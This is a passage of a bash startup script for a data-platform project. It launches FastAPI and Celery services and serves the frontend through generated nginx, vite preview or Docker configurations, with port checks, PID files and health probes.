#!/bin/bash
# ═══════════════════════════════════════════════════════════════
# AI-DataHub 数据中台 — 全量启动脚本（非容器化）
# 用法: ./start-all.sh [选项] [服务名]
#   ./start-all.sh              # 前台启动所有服务（日志合并输出到控制台）
#   ./start-all.sh -d           # 后台守护模式（日志写入 logs/ 目录）
#   ./start-all.sh authservice  # 前台启动指定服务
#   ./start-all.sh celery       # 只启动 Celery worker + beat
#   ./start-all.sh status       # 查看服务状态
#
# 前端形态由根 .env 的三个键决定（解析口径唯一在 backend/scripts/frontend_port.sh）：
#   FRONTEND_MODE=dev           本地开发：vite dev server，缺省只绑 127.0.0.1
#   FRONTEND_MODE=static        服务器部署唯一形态：npm run build → dist 由静态服务器托管
#   FRONTEND_HOST               绑定地址（dev 缺省 127.0.0.1 / static 缺省 0.0.0.0）
#   FRONTEND_STATIC_SERVER      nginx（缺省，配置生成在 runtime/nginx/）| docker（本地镜像托管，无需装 nginx）| preview（仅临时验证）
# static 形态的 dist 来源（实现见 backend/scripts/frontend_dist.sh）：
#   FRONTEND_DIST_SOURCE=auto   有与当前源码指纹一致的 dist-bundles/dist-<fp>.tar.gz 就安装，否则本地编译
#   FRONTEND_DIST_SOURCE=bundle 服务器推荐：必须命中包，否则启动失败（永不在服务器编译，不会 OOM）
#   FRONTEND_DIST_SOURCE=build  永远本地编译
# 产物准备一律发生在 web/celery 启动之前（先编译后运行）：运行态内存占住后再编译没有余量，
# 编译会被 OOM 杀掉，而服务已经在跑，恢复只能整机重启。
# 服务器上切勿用 dev 形态对外：dev server 有服务端执行面（GHSA-p4f5-76q4-ffq7）。
# ═══════════════════════════════════════════════════════════════

PROJECT_ROOT="$(cd "$(dirname "$0")" && pwd)"
LOG_DIR="$PROJECT_ROOT/logs"
PID_DIR="$PROJECT_ROOT/pids"
PYTHONPATH="$PROJECT_ROOT"
PYTHON="$PROJECT_ROOT/venv/bin/python"

# 创建日志和PID目录
mkdir -p "$LOG_DIR" "$PID_DIR"

# 颜色输出
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
NC='\033[0m'

log_info()  { echo -e "${GREEN}[INFO]${NC}  $1"; }
log_warn()  { echo -e "${YELLOW}[WARN]${NC}  $1"; }
log_error() { echo -e "${RED}[ERROR]${NC} $1"; }

# 前台模式：每个服务的彩色标签（用于区分不同服务的日志）
FG_COLORS=('\033[0;36m' '\033[0;35m' '\033[0;33m' '\033[0;32m' '\033[0;34m' '\033[0;31m' '\033[1;36m' '\033[1;35m' '\033[1;33m' '\033[1;32m')
FG_PIDS=()        # 前台模式追踪的所有进程 PID
FG_MODE=false     # 是否前台模式运行

# ═══════════════════════════════════════════════════════════════
# 服务定义: name:module:port —— 唯一权威清单在 backend/scripts/services.conf
# ═══════════════════════════════════════════════════════════════
SERVICES_CONF="$PROJECT_ROOT/backend/scripts/services.conf"
if [ ! -f "$SERVICES_CONF" ]; then
    log_error "缺少服务注册表: $SERVICES_CONF"
    exit 1
fi
mapfile -t SERVICES < <(grep -vE '^\s*(#|$)' "$SERVICES_CONF")

# DataEngine 服务（Rust 二进制）

# Celery 定时任务进程（无端口，经 Redis broker 通信；beat 有 Redis 租约防多实例）
CELERY_APP="backend.modules.flow.tasks.celery_app"
# web 与 dashboard-refresh-worker 必须共享按源并发上限；Redis 故障时拒接，不降级本地闸门。
export QUERY_GATE_BACKEND="${QUERY_GATE_BACKEND:-redis}"
CELERY_PROCS=("celery-worker" "dashboard-refresh-worker" "celery-beat")

# 前端服务（特殊处理）—— 端口不在本脚本写死，唯一口径见 backend/scripts/frontend_port.sh
# （读根目录 .env 的 FRONTEND_PORT，缺省 3000；与 docker-compose.full.yml 同源）
# 同一个文件还解析 FRONTEND_MODE（dev|static）/ FRONTEND_HOST / FRONTEND_STATIC_SERVER，
# 三种启动形态的口径只允许存在那一份实现。
FRONTEND_DIR="$PROJECT_ROOT/frontend"
FRONTEND_DIST="$FRONTEND_DIR/dist"
# static 模式生成的 nginx 配置/临时目录（非 root 可跑，不碰系统 /etc/nginx）
FRONTEND_NGINX_DIR="$PROJECT_ROOT/runtime/nginx"
FRONTEND_NGINX_CONF="$FRONTEND_NGINX_DIR/frontend.conf"
# docker 形态的配置副本：从 frontend/nginx.conf 派生（参数化 listen 与上游），
# 容器名/镜像由 frontend_port.sh 解析（与 stop/kill 同源）
FRONTEND_DOCKER_CONF="$FRONTEND_NGINX_DIR/frontend.container.conf"
# shellcheck source=backend/scripts/frontend_port.sh
source "$PROJECT_ROOT/backend/scripts/frontend_port.sh"
# shellcheck source=backend/scripts/frontend_dist.sh
# 依赖顺序：必须在 frontend_port.sh 之后（复用它解析出的 FRONTEND_DIST_* 键）
source "$PROJECT_ROOT/backend/scripts/frontend_dist.sh"

# ═══════════════════════════════════════════════════════════════
# 函数: 启动单个服务
# ═══════════════════════════════════════════════════════════════
start_service() {
    local name="$1"
    local module="$2"
    local port="$3"
    local pid_file="$PID_DIR/${name}.pid"
    local log_file="$LOG_DIR/${name}.log"

    # 检查是否已运行
    if [ -f "$pid_file" ]; then
        local old_pid=$(cat "$pid_file")
        if kill -0 "$old_pid" 2>/dev/null; then
            log_warn "${name} 已在运行 (PID: $old_pid, 端口: $port)"
            return 0
        else
            rm -f "$pid_file"
        fi
    fi

    # 检查端口是否被占用
    if lsof -i :"$port" -sTCP:LISTEN -t >/dev/null 2>&1; then
        local occupied_pid=$(lsof -i :"$port" -sTCP:LISTEN -t 2>/dev/null | head -1)
        log_error "${name} 端口 $port 已被进程 $occupied_pid 占用"
        return 1
    fi

    log_info "启动 ${name} (端口: $port)..."

    # 启动服务（后台运行，日志写文件；不用 tee 子进程，避免占住调用方管道）
    cd "$PROJECT_ROOT"
    PYTHONPATH="$PYTHONPATH" nohup "$PYTHON" -m uvicorn "${module}:app" \
        --host 0.0.0.0 \
        --port "$port" \
        --log-level info \
        >> "$log_file" 2>&1 < /dev/null &

    local pid=$!
    echo "$pid" > "$pid_file"

    # 等待启动
    sleep 2
    if kill -0 "$pid" 2>/dev/null; then
        log_info "${name} 启动成功 (PID: $pid, 端口: $port)"
    else
        log_error "${name} 启动失败，查看日志: $log_file"
        rm -f "$pid_file"
        return 1
    fi
}

# ═══════════════════════════════════════════════════════════════
# 函数: 启动 web（web 入口，单进程绑定注册表监听口——Phase 4 进程终态，当前单一 :8000）
# ═══════════════════════════════════════════════════════════════
# 全部模块 router 拼进一个 FastAPI app（backend/app/main.py），
# 经 backend.app.serve 一个进程绑定 services.conf 登记的端口（只有一个监听口）。
all_service_ports() {
    printf '%s\n' "${SERVICES[@]}" | cut -d: -f3
}

start_web() {
    local pid_file="$PID_DIR/web.pid"
    local log_file="$LOG_DIR/web.log"

    if [ -f "$pid_file" ]; then
        local old_pid=$(cat "$pid_file")
        if kill -0 "$old_pid" 2>/dev/null; then
            log_warn "web 已在运行 (PID: $old_pid)"
            return 0
        else
            rm -f "$pid_file"
        fi
    fi

    # 注册表端口必须空闲（单进程一次绑定）
    local ports=""
    while read -r port; do
        ports="$ports $port"
        if lsof -i :"$port" -sTCP:LISTEN -t >/dev/null 2>&1; then
            local occupied_pid=$(lsof -i :"$port" -sTCP:LISTEN -t 2>/dev/null | head -1)
            log_error "web 端口 $port 已被进程 $occupied_pid 占用"
            return 1
        fi
    done < <(all_service_ports)

    log_info "启动 web (端口:${ports})..."
    cd "$PROJECT_ROOT"
    PYTHONPATH="$PYTHONPATH" nohup "$PYTHON" -m backend.app.serve \
        --host 0.0.0.0 --log-level info \
        >> "$log_file" 2>&1 < /dev/null &

    local pid=$!
    echo "$pid" > "$pid_file"

    sleep 2
    if kill -0 "$pid" 2>/dev/null; then
        log_info "web 启动成功 (PID: $pid, 端口:${ports})"
    else
        log_error "web 启动失败，查看日志: $log_file"
        rm -f "$pid_file"
        return 1
    fi
}

# ═══════════════════════════════════════════════════════════════
# 函数: 启动 Celery worker / beat（后台守护模式）
# ═══════════════════════════════════════════════════════════════
# 按 cmdline 查找 celery 实例（前台实例不写 pid 文件，只靠 pid 文件查重会漏，
# 叠加启动会产生双 worker/双 beat，定时任务会被重复调度）
# role: celery-worker | dashboard-refresh-worker | celery-beat
find_celery_pids() {
    local role="$1" kw="worker" queue="-Q scheduled,default"
    if [ "$role" = "celery-beat" ]; then
        kw="beat"; queue=" beat"
    elif [ "$role" = "dashboard-refresh-worker" ]; then
        queue="-Q dashboard_refresh"
    fi
    ps -eo pid,cmd | awk -v app="$CELERY_APP" -v kw=" $kw" -v queue="$queue" \
        '$2 != "awk" && index($0, "-m celery -A " app) > 0 && index($0, kw) > 0 && index($0, queue) > 0 {print $1}'
}

# 构造指定 Celery 进程的命令到全局数组 CELERY_CMD
build_celery_cmd() {
    local name="$1"
    if [ "$name" = "celery-worker" ]; then
        CELERY_CMD=("$PYTHON" -m celery -A "$CELERY_APP" worker -Q scheduled,default -l info -c 4)
    elif [ "$name" = "dashboard-refresh-worker" ]; then
        CELERY_CMD=(env VIZ_CHART_WORKERS=4 "$PYTHON" -m celery -A "$CELERY_APP" worker -Q dashboard_refresh -l info -c 1)
    else
        CELERY_CMD=("$PYTHON" -m celery -A "$CELERY_APP" beat -l info)
    fi
}

start_celery_process() {
    local name="$1"
    local pid_file="$PID_DIR/${name}.pid"
    local log_file="$LOG_DIR/${name}.log"

    if [ -f "$pid_file" ]; then
        local old_pid=$(cat "$pid_file")
        if kill -0 "$old_pid" 2>/dev/null; then
            log_warn "${name} 已在运行 (PID: $old_pid)"
            return 0
        fi
        rm -f "$pid_file"
    fi

    # pid 文件之外再按 cmdline 兜底查重（已有实例则不叠加）
    local existing=$(find_celery_pids "$name" | tr '\n' ' ')
    if [ -n "$existing" ]; then
        log_warn "${name} 已有实例运行 (PID: ${existing}), 跳过启动"
        return 0
    fi

    log_info "启动 ${name}..."

    build_celery_cmd "$name"
    cd "$PROJECT_ROOT"
    PYTHONPATH="$PYTHONPATH" nohup "${CELERY_CMD[@]}" \
        >> "$log_file" 2>&1 < /dev/null &

    local pid=$!
    echo "$pid" > "$pid_file"

    sleep 2
    if kill -0 "$pid" 2>/dev/null; then
        log_info "${name} 启动成功 (PID: $pid)"
    else
        log_error "${name} 启动失败，查看日志: $log_file"
        rm -f "$pid_file"
        return 1
    fi
}

start_celery() {
    local success=0 fail=0
    for name in "${CELERY_PROCS[@]}"; do
        if start_celery_process "$name"; then ((success++)); else ((fail++)); fi
    done
    [ $fail -eq 0 ]
}

# ═══════════════════════════════════════════════════════════════
# 函数: 停止单个服务
# ═══════════════════════════════════════════════════════════════
stop_service() {
    local name="$1"
    local pid_file="$PID_DIR/${name}.pid"

    if [ ! -f "$pid_file" ]; then
        log_warn "${name} 未在运行"
        return 0
    fi

    local pid=$(cat "$pid_file")
    if kill -0 "$pid" 2>/dev/null; then
        log_info "停止 ${name} (PID: $pid)..."
        kill "$pid"
        # 等待进程退出
        for i in {1..10}; do
            if ! kill -0 "$pid" 2>/dev/null; then
                break
            fi
            sleep 1
        done
        # 如果还在运行，强制终止
        if kill -0 "$pid" 2>/dev/null; then
            log_warn "${name} 未响应，强制终止..."
            kill -9 "$pid" 2>/dev/null
        fi
        rm -f "$pid_file"
        log_info "${name} 已停止"
    else
        log_warn "${name} 进程已不存在"
        rm -f "$pid_file"
    fi
}

# ═══════════════════════════════════════════════════════════════
# 函数: 启动 DataEngine（Rust 二进制）
# ═══════════════════════════════════════════════════════════════
# ═══════════════════════════════════════════════════════════════
# 函数: 停止 DataEngine
# ═══════════════════════════════════════════════════════════════
# ═══════════════════════════════════════════════════════════════
# 函数: 启动前端
# ═══════════════════════════════════════════════════════════════
# 查找监听指定端口的进程 PID：ss → lsof → pgrep 三级兜底（与 kill-ports.sh 同口径）。
# 历史缺陷：只认 lsof 的环境（未安装 / 无权限映射 PID）永远查不到监听进程，
# 表现为“启动超时”而 dev server 其实已经起来——检测失败不得伪装成启动失败。
find_listen_pid() {
    local port="$1" pid=""
    if command -v ss >/dev/null 2>&1; then
        pid=$(ss -ltnp "sport = :${port}" 2>/dev/null | grep -oE 'pid=[0-9]+' | head -1 | cut -d= -f2)
    fi
    if [ -z "$pid" ] && command -v lsof >/dev/null 2>&1; then
        pid=$(lsof -i :"${port}" -sTCP:LISTEN -t 2>/dev/null | head -1)
    fi
    if [ -z "$pid" ] && command -v pgrep >/dev/null 2>&1; then
        # 锚定 node vite 进程本体（npm/sh 包装层的 PID 杀不掉 dev server）
        pid=$(pgrep -f "node .*vite --port ${port} --strictPort" 2>/dev/null | head -1)
    fi
    printf '%s' "$pid"
}

# 失败必须可诊断：错误信息直接带出日志尾巴，不再只丢一句“查看日志”（no-silent-degradation）
print_log_tail() {
    local log_file="$1"
    if [ ! -f "$log_file" ]; then
        echo "  （日志文件不存在: $log_file）"
        return 0
    fi
    echo "  ── ${log_file} 最后 20 行 ──"
    tail -20 "$log_file" | sed 's/^/  /'
    echo "  ────────────────────────────"
}

# ═══════════════════════════════════════════════════════════════
# 前端 static 模式（FRONTEND_MODE=static）：构建产物 + 静态托管
# ═══════════════════════════════════════════════════════════════
# 为什么 dev 与 static 必须分开：dev server 按 URL 转换任意模块、直出源码，
# 历史上所有 Vite 高危漏洞（如 GHSA-p4f5-76q4-ffq7 的 __vite-browser-external
# 模块 id 未转义 → import.meta.glob 服务端 eval → RCE）都只打 dev server。
# static 只吐 dist/ 静态文件，服务端不存在执行面。

# 前端是否已在运行（pid 文件存活）。
# 用途：重跑启动脚本时前端若已在跑，就不重复预编译（与改造前同语义：
# 已有前端不因“先编译后运行”重排而白白多编一次）。
# 过期登记的兜底由 start_frontend 自己负责：它会识别 pid 实际监听口与配置不符并重启，
# 重启路径仍会经 start_frontend_static → ensure_frontend_dist 重新确保产物。
frontend_pid_alive() {
    local pid_file="$PID_DIR/frontend.pid" pid
    [ -f "$pid_file" ] || return 1
    pid=$(cat "$pid_file" 2>/dev/null) || return 1
    [ -n "$pid" ] && kill -0 "$pid" 2>/dev/null
}

# 构建产物：失败一律 fail-loud（带日志尾巴），不拿空的/旧的 dist 顶上。
build_frontend() {
    local log_file="$LOG_DIR/frontend-build.log"

    if [ ! -d "$FRONTEND_DIR/node_modules" ]; then
        log_error "frontend/node_modules 不存在，无法构建：先跑 ./setup-local.sh 安装依赖"
        return 1
    fi

    log_info "构建前端 (npm run build → dist/)..."
    # 内存预算：tsc + vite build 在 2G 默认堆下会 OOM（本仓已实测）。
    # 仅在调用方未设 NODE_OPTIONS 时补缺省——已设值一律沿用，不掩盖外部环境问题
    # （例如遗留的 --require preload 写错路径，必须让它报错而不是被我们默默覆盖）。
    if ! ( cd "$FRONTEND_DIR" && {
                if [ -z "${NODE_OPTIONS:-}" ]; then
                    export NODE_OPTIONS="--max-old-space-size=4096"
                fi
                npm run build
            } ) >> "$log_file" 2>&1; then
        log_error "前端构建失败 (日志: $log_file)"
        print_log_tail "$log_file"
        return 1
    fi

    if [ ! -s "$FRONTEND_DIST/index.html" ]; then
        log_error "构建结束但 $FRONTEND_DIST/index.html 缺失或为空：拒绝启动空白站点"
        print_log_tail "$log_file"
        return 1
    fi
    log_info "构建完成: $FRONTEND_DIST"
    return 0
}

# 生成 nginx 配置：非 root 运行，pid/日志/临时目录全落在项目内（不碰 /etc/nginx、
# 不碰 /var/lib/nginx）。不 include 发行版的 mime.types，避免路径差异导致启动失败。
write_frontend_nginx_conf() {
    local backend_port
    backend_port=$(all_service_ports | head -1)
    mkdir -p "$FRONTEND_NGINX_DIR/temp"

    cat > "$FRONTEND_NGINX_CONF" <<'NGINX_CONF'
# ⚠ 由 ./start-all.sh 生成（FRONTEND_MODE=static），每次启动重写，勿手改。
worker_processes 1;
pid __FRONTEND_NGINX_DIR__/nginx.pid;
error_log __LOG_DIR__/nginx-error.log warn;

events { worker_connections 1024; }

http {
    default_type application/octet-stream;
    types {
        text/html html htm;
        text/css css;
        text/javascript js mjs;
        application/json json map;
        application/xml xml;
        image/svg+xml svg;
        image/png png;
        image/jpeg jpg jpeg;
        image/gif gif;
        image/webp webp;
        image/x-icon ico;
        font/woff woff;
        font/woff2 woff2;
        font/ttf ttf;
        text/plain txt;
        application/wasm wasm;
        application/pdf pdf;
    }
    sendfile on;
    tcp_nopush on;
    keepalive_timeout 65;
    server_tokens off;
    # 附件/表格上传：与后端上限对齐，两处口径不得分叉
    client_max_body_size 200m;

    gzip on;
    gzip_types text/plain text/css application/json text/javascript application/xml image/svg+xml;
    gzip_min_length 1000;

    access_log __LOG_DIR__/nginx-access.log;

    # TLS 在外层终结时，本机 nginx 只监听 http：必须把外层协议透传下去。
    # 写死 $scheme 恒为 http，会覆盖外层的 https → FastAPI「缺尾斜杠 301」
    # 生成 http:// 绝对 Location，被浏览器按 Mixed Content 拦死。
    map $http_x_forwarded_proto $adh_forwarded_proto {
        default $http_x_forwarded_proto;
        ""      $scheme;
    }

    client_body_temp_path __FRONTEND_NGINX_DIR__/temp/client_body;
    proxy_temp_path       __FRONTEND_NGINX_DIR__/temp/proxy;
    fastcgi_temp_path     __FRONTEND_NGINX_DIR__/temp/fastcgi;
    uwsgi_temp_path       __FRONTEND_NGINX_DIR__/temp/uwsgi;
    scgi_temp_path        __FRONTEND_NGINX_DIR__/temp/scgi;

    server {
        listen __FRONTEND_HOST__:__FRONTEND_PORT__;
        server_name _;
        root __FRONTEND_DIST__;
        index index.html;

        # 后端 API 与 SSE（Chat/执行流）：与 vite dev 代理同口径（/api 单条通配）
        location /api/ {
            proxy_pass http://127.0.0.1:__BACKEND_PORT__;
            proxy_http_version 1.1;
            proxy_set_header Host $host;
            proxy_set_header X-Real-IP $remote_addr;
            proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;
            # 透传外层协议（见 http 块里的 map）：写 $scheme 会让 https 页面拿到 http 跳转
            proxy_set_header X-Forwarded-Proto $adh_forwarded_proto;
            proxy_set_header X-Forwarded-Host $host;
            # 第二道防线：外层未传协议时上游仍会生成 http:// 绝对跳转，归一为相对路径
            proxy_redirect ~^http://[^/]+(/.*)$ $1;
            proxy_set_header Connection '';
            proxy_buffering off;
            proxy_cache off;
            proxy_read_timeout 600s;
        }

        # 构建产物带内容 hash：长缓存
        location ~* \.(js|mjs|css|png|jpg|jpeg|gif|ico|svg|webp|woff|woff2|ttf|eot|map)$ {
            expires 30d;
            add_header Cache-Control "public, immutable";
            try_files $uri =404;
        }

        # 看板独立嵌入页：/embed 与 /embed/view/{id} 回退 embed.html（无登录外壳）。
        # CSP frame-ancestors 默认 'self'；跨源 iframe 宿主请改为具体宿主 origin（WebView loadUrl 不受其限制）。
        location /embed/ {
            try_files $uri $uri/ /embed.html;
            add_header Cache-Control "no-cache";
            add_header Content-Security-Policy "frame-ancestors 'self'" always;
        }
        location = /embed {
            try_files $uri /embed.html;
            add_header Cache-Control "no-cache";
            add_header Content-Security-Policy "frame-ancestors 'self'" always;
        }
        location = /embed.html {
            add_header Cache-Control "no-cache";
            add_header Content-Security-Policy "frame-ancestors 'self'" always;
        }

        # SPA 回退：index.html 必须不缓存，否则发版后浏览器拿旧清单白屏
        location / {
            try_files $uri $uri/ /index.html;
            add_header Cache-Control "no-cache";
        }
    }
}
NGINX_CONF

    sed -i \
        -e "s|__FRONTEND_NGINX_DIR__|$FRONTEND_NGINX_DIR|g" \
        -e "s|__LOG_DIR__|$LOG_DIR|g" \
        -e "s|__FRONTEND_HOST__|$FRONTEND_HOST|g" \
        -e "s|__FRONTEND_PORT__|$FRONTEND_PORT|g" \
        -e "s|__FRONTEND_DIST__|$FRONTEND_DIST|g" \
        -e "s|__BACKEND_PORT__|$backend_port|g" \
        "$FRONTEND_NGINX_CONF"
    return 0
}

# static + nginx（缺省）：非 root、高位端口。对外的 80 端口由系统 nginx/安全组承接。
start_frontend_nginx() {
    local pid_file="$1"
    local log_file="$2"

    if ! command -v nginx >/dev/null 2>&1; then
        log_error "FRONTEND_MODE=static + FRONTEND_STATIC_SERVER=nginx，但本机没有 nginx"
        log_error "  ① 安装：apt-get install -y nginx（Debian/Ubuntu）| yum install -y nginx（RHEL 系）"
        log_error "  ② 容器托管：docker compose -f docker-compose.full.yml up -d --build frontend"
        log_error "  ③ 临时验证（非生产）：FRONTEND_STATIC_SERVER=preview ./start-all.sh -d"
        return 1
    fi

    # 非 root 不能绑 <1024：80 应由系统 nginx 以 root 监听，再反代到本端口
    if [ "$FRONTEND_PORT" -lt 1024 ] && [ "$(id -u)" -ne 0 ]; then
        log_error "端口 $FRONTEND_PORT < 1024 需 root 绑定，本脚本以非 root 运行"
        log_error "  改用高位端口（如 FRONTEND_PORT=3000），由系统 nginx 监听 80 反代过来"
        return 1
    fi

    write_frontend_nginx_conf || return 1

    log_info "校验 nginx 配置: $FRONTEND_NGINX_CONF"
    if ! nginx -t -c "$FRONTEND_NGINX_CONF" -p "$FRONTEND_NGINX_DIR" >> "$log_file" 2>&1; then
        log_error "nginx 配置校验失败 (日志: $log_file)"
        print_log_tail "$log_file"
        return 1
    fi

    log_info "启动 frontend (static/nginx, ${FRONTEND_HOST}:${FRONTEND_PORT})..."
    if ! nginx -c "$FRONTEND_NGINX_CONF" -p "$FRONTEND_NGINX_DIR" >> "$log_file" 2>&1; then
        log_error "nginx 启动失败 (日志: $log_file)"
        print_log_tail "$log_file"
        return 1
    fi

    # daemon 模式下 master pid 由配置指定；等它落盘并存活，再用它登记（不能按端口取：
    # 端口上可能是 worker，kill worker 会被 master 重启，显得“停不掉”）。
    local master_pid="" _i
    for _i in $(seq 1 20); do
        if [ -s "$FRONTEND_NGINX_DIR/nginx.pid" ]; then
            master_pid=$(cat "$FRONTEND_NGINX_DIR/nginx.pid")
            if [ -n "$master_pid" ] && kill -0 "$master_pid" 2>/dev/null; then
                break
            fi
        fi
        sleep 1
    done

    if [ -z "$master_pid" ] || ! kill -0 "$master_pid" 2>/dev/null; then
        log_error "nginx 未产出有效 master pid ($FRONTEND_NGINX_DIR/nginx.pid)"
        print_log_tail "$LOG_DIR/nginx-error.log"
        return 1
    fi

    # 就绪探测：端口 listen 不等于站点可用（root 配错/权限不对都会 403 或 500）
    local probe_host="$FRONTEND_HOST"
    [ "$probe_host" = "0.0.0.0" ] && probe_host="127.0.0.1"
    if command -v curl >/dev/null 2>&1 \
        && ! curl -sf -o /dev/null -m 5 "http://${probe_host}:${FRONTEND_PORT}/"; then
        log_error "nginx 已启动但 http://${probe_host}:${FRONTEND_PORT}/ 返回失败"
        print_log_tail "$LOG_DIR/nginx-error.log"
        kill "$master_pid" 2>/dev/null
        return 1
    fi

    echo "$master_pid" > "$pid_file"
    log_info "frontend 启动成功 (PID: $master_pid, ${FRONTEND_HOST}:${FRONTEND_PORT}, static/nginx)"
    return 0
}

# static + vite preview：只是“本机没有 nginx”时的临时手段。
# 它不跑 dev 的模块转换管道（因此不受 dev server 那类漏洞影响），但没有生产级并发/缓存，
# 必须在启动日志里显式声明“非生产”，不得静默当生产用。
start_frontend_preview() {
    local pid_file="$1"
    local log_file="$2"

    log_warn "FRONTEND_STATIC_SERVER=preview：vite preview 仅供临时验证，不是生产服务器"
    cd "$FRONTEND_DIR"
    if command -v setsid >/dev/null 2>&1; then
        setsid nohup npm run preview -- --host "$FRONTEND_HOST" --port "$FRONTEND_PORT" --strictPort \
            >> "$log_file" 2>&1 < /dev/null &
    else
        nohup npm run preview -- --host "$FRONTEND_HOST" --port "$FRONTEND_PORT" --strictPort \
            >> "$log_file" 2>&1 < /dev/null &
    fi
    local npm_pid=$!

    local wait_max="${FRONTEND_START_TIMEOUT:-60}" _i preview_pid=""
    [[ "$wait_max" =~ ^[0-9]+$ ]] || wait_max=60
    for _i in $(seq 1 "$wait_max"); do
        preview_pid=$(find_listen_pid "$FRONTEND_PORT")
        [ -n "$preview_pid" ] && break
        if ! kill -0 "$npm_pid" 2>/dev/null; then
            log_error "frontend(preview) 启动失败：npm 进程已退出 (日志: $log_file)"
            print_log_tail "$log_file"
            return 1
        fi
        sleep 1
    done

    if [ -z "$preview_pid" ]; then
        log_error "frontend(preview) 启动超时：${wait_max}s 内未监听 $FRONTEND_PORT (日志: $log_file)"
        print_log_tail "$log_file"
        kill -- -"$npm_pid" 2>/dev/null || kill "$npm_pid" 2>/dev/null
        return 1
    fi

    echo "$preview_pid" > "$pid_file"
    log_info "frontend 启动成功 (PID: $preview_pid, ${FRONTEND_HOST}:${FRONTEND_PORT}, static/preview)"
    return 0
}

# docker 托管用的配置：不另写一份 server 块（三份必然漂移），从 frontend/nginx.conf
# 派生——它是容器路径、SPA 回退、缓存与上传上限的唯一真源（compose 也用这一份）。
# 只替换两处参数化值: listen 与 /api 上游。
write_frontend_docker_conf() {
    local backend_port="$1"
    local src="$FRONTEND_DIR/nginx.conf"

    if [ ! -f "$src" ]; then
        log_error "缺少配置真源 $src，无法启动 docker 静态服务器"
        return 1
    fi
    mkdir -p "$FRONTEND_NGINX_DIR" || return 1
    sed -e "s|^[[:space:]]*listen 80;|    listen ${FRONTEND_HOST}:${FRONTEND_PORT};|" \
        -e "s|http://backend:8000|http://127.0.0.1:${backend_port}|" \
        "$src" > "$FRONTEND_DOCKER_CONF" || return 1

    # 替换没命中就是口径漂移（有人改了源文件写法），必须显式失败：
    # 否则会拿一份监听 80、上游写 backend 的配置起容器，表现为 502/打不开且难归因
    if ! grep -q "listen ${FRONTEND_HOST}:${FRONTEND_PORT};" "$FRONTEND_DOCKER_CONF"; then
        log_error "派生容器配置失败: listen 未按 FRONTEND_PORT=${FRONTEND_PORT} 替换（检查 $src）"
        return 1
    fi
    if ! grep -q "http://127.0.0.1:${backend_port}" "$FRONTEND_DOCKER_CONF"; then
        log_error "派生容器配置失败: 上游未替换为 127.0.0.1:${backend_port}（检查 $src 的 proxy_pass）"
        return 1
    fi
    return 0
}

# static + docker: 用本地已有镜像托管同一份 dist（宿主机不装 nginx）。
# 起完必探活: 容器 running 不等于服务可用（配置错/上游错会 502），失败即删容器不留半态。
start_frontend_docker() {
    local pid_file="$1"
    local log_file="$2"
    local backend_port
    backend_port=$(all_service_ports | head -1)

    # --network host 是本方案的前提：容器内 127.0.0.1 即宿主机，/api 才能到后端
    if [ "$(uname -s)" != "Linux" ]; then
        log_error "FRONTEND_STATIC_SERVER=docker 依赖 --network host（容器内 127.0.0.1 指向宿主机后端），仅支持 Linux"
        log_error "  开发机请改用 FRONTEND_STATIC_SERVER=preview"
        return 1
    fi
    if ! command -v docker >/dev/null 2>&1; then
        log_error "FRONTEND_STATIC_SERVER=docker，但本机没有 docker 命令"
        log_error "  装 docker；或改用 FRONTEND_STATIC_SERVER=nginx（需宿主机 nginx）"
        return 1
    fi
    if ! docker image inspect "$FRONTEND_DOCKER_IMAGE" >/dev/null 2>&1; then
        log_error "本地没有镜像 $FRONTEND_DOCKER_IMAGE（不自动 pull: 离线机器上会表现成启动超时）"
        log_error "  先 docker pull $FRONTEND_DOCKER_IMAGE，或在 .env 设 FRONTEND_DOCKER_IMAGE=<已有镜像>"
        return 1
    fi
    write_frontend_docker_conf "$backend_port" || return 1

    # 残留收口：同名容器（上次未正常收尾）或占着前端端口的容器（手工 docker run 的名字不同）：
    # 不清掉的话 docker run 会因名字冲突/端口占用失败，或新容器起不来而旧容器继续对外服务。
    if ! remove_frontend_container "$FRONTEND_PORT"; then
        log_error "旧前端容器未能删除，先手工处理后再启动（docker ps / docker rm -f <name>）"
        return 1
    fi

    log_info "启动 frontend 容器 ($FRONTEND_DOCKER_IMAGE, ${FRONTEND_HOST}:${FRONTEND_PORT}, static/docker)"
    # --name 供 stop/kill 按名收口；:z 给 CentOS/RHEL 的 SELinux 挂载打标签
    # 只挂产物与配置: 容器不构建，发版只需重跑 npm run build（不必重建容器/镜像）
    {
        echo "=== $(date '+%F %T') docker run $FRONTEND_DOCKER_CONTAINER ($FRONTEND_DOCKER_IMAGE) ==="
        docker run -d \
            --name "$FRONTEND_DOCKER_CONTAINER" \
            --network host \
            --restart unless-stopped \
            -v "$FRONTEND_DIST:/usr/share/nginx/html:ro,z" \
            -v "$FRONTEND_DOCKER_CONF:/etc/nginx/conf.d/default.conf:ro,z" \
            "$FRONTEND_DOCKER_IMAGE" 2>&1
    } | tee -a "$log_file"

    local wait_max="${FRONTEND_START_TIMEOUT:-30}"
    [[ "$wait_max" =~ ^[0-9]+$ ]] || wait_max=30
    local probe_host="$FRONTEND_HOST"
    [ "$probe_host" = "0.0.0.0" ] && probe_host="127.0.0.1"
    local ok="" i
    for i in $(seq 1 "$wait_max"); do
        if docker container inspect -f '{{.State.Running}}' "$FRONTEND_DOCKER_CONTAINER" 2>/dev/null | grep -q true \
            && curl -sf -m 3 -o /dev/null "http://${probe_host}:${FRONTEND_PORT}/"; then
            ok=1
            break
        fi
        sleep 1
    done
    if [ -z "$ok" ]; then
        log_error "frontend(docker) 探活失败: ${wait_max}s 内 ${probe_host}:${FRONTEND_PORT} 不响应"
        docker logs --tail 40 "$FRONTEND_DOCKER_CONTAINER" 2>&1 | sed 's/^/    /'
        # 回滚同样走统一收口（删后核验）：删不掉就留了半态，必须显式报错而不是假装回滚成功
        if ! remove_frontend_container "$FRONTEND_PORT"; then
            log_error "失败的容器未能自动删除：先手工 docker ps / docker rm -f <容器名> 再重跑"
            return 1
        fi
        log_warn "已删除失败的容器；按上方日志修复后重跑 ./start-all.sh frontend -d"
        return 1
    fi

    local c_pid
    c_pid=$(docker inspect -f '{{.State.Pid}}' "$FRONTEND_DOCKER_CONTAINER" 2>/dev/null)
    if [ -n "$c_pid" ] && [ "$c_pid" != "0" ]; then
        echo "$c_pid" > "$pid_file"
        log_info "frontend 启动成功 (容器: $FRONTEND_DOCKER_CONTAINER, PID: $c_pid, 端口: $FRONTEND_PORT)"
    else
        log_warn "容器已起但未解析到 PID，stop-all.sh 将按容器名收口"
